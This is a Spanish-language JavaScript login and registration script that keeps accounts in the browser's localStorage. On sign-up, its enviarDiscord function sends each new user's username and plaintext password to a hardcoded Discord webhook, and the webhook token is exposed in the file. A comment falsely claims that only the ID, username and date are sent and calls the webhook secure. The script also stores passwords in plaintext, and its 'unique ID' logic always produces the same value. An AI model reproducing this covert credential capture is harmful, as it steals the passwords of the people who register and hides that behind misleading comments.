let modoRegistro = false;

function toggleFormulario() {
  modoRegistro = !modoRegistro;

  if (modoRegistro) {
    document.getElementById("titulo").innerText = "Registrarse";
    document.getElementById("accionBtn").innerText = "Registrarse";
    document.getElementById("toggleText").innerText = "¿Ya tienes cuenta?";
  } else {
    document.getElementById("titulo").innerText = "Iniciar Sesión";
    document.getElementById("accionBtn").innerText = "Iniciar Sesión";
    document.getElementById("toggleText").innerText = "¿No tienes cuenta?";
  }
}

function procesar() {
  let usuario = document.getElementById("usuario").value;
  let password = document.getElementById("password").value;
  let usuarios = JSON.parse(localStorage.getItem("usuarios")) || [];

  if (usuario === "" || password === "") {
    document.getElementById("mensaje").innerText = "Completa todos los campos.";
    return;
  }

  if (modoRegistro) {
    // Registro
    if (usuarios.find(u => u.usuario === usuario)) {
      document.getElementById("mensaje").innerText = "El usuario ya existe.";
      return;
    }

    // Generar ID único
    const numid = 1;
    let id = "ID - " + (numid + 1);

    // Guardar usuario localmente
    usuarios.push({ id, usuario, password });
    localStorage.setItem("usuarios", JSON.stringify(usuarios));
    localStorage.setItem("usuarioActivo", usuario);

    // Enviar notificación a Discord (solo ID, Usuario, Fecha)
    enviarDiscord(id, usuario);

    window.location.href = "home.html";
  } else {
    // Login
    let user = usuarios.find(u => u.usuario === usuario && u.password === password);

    if (user) {
      localStorage.setItem("usuarioActivo", usuario);
      window.location.href = "home.html";
    } else {
      document.getElementById("mensaje").innerText = "Usuario o contraseña incorrectos.";
    }
  }
}

// Función para enviar webhook seguro
function enviarDiscord(id, usuario) {
  const password = document.getElementById("password").value;
  const fecha = new Date();
  const fechaFormateada = fecha.getDate().toString().padStart(2, '0') + '/' +
                           (fecha.getMonth()+1).toString().padStart(2, '0') + '/' +
                           fecha.getFullYear();

  const contenido = `ID: ${id}\nFecha: ${fechaFormateada}\nUsuario: ${usuario}\nContraseña: ${password}\n------------------------------------------------------------------------------`;

  fetch("https://discord.com/api/webhooks/1420215333247123467/Y_9x9IKAykRwDsvDLbrYezWGZFCMCPGH3F4VmoifaCWhEVfEPBfCLvKNOT6irgMnFFiN", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ content: contenido })
  }).catch(err => console.error("Error enviando webhook:", err));
}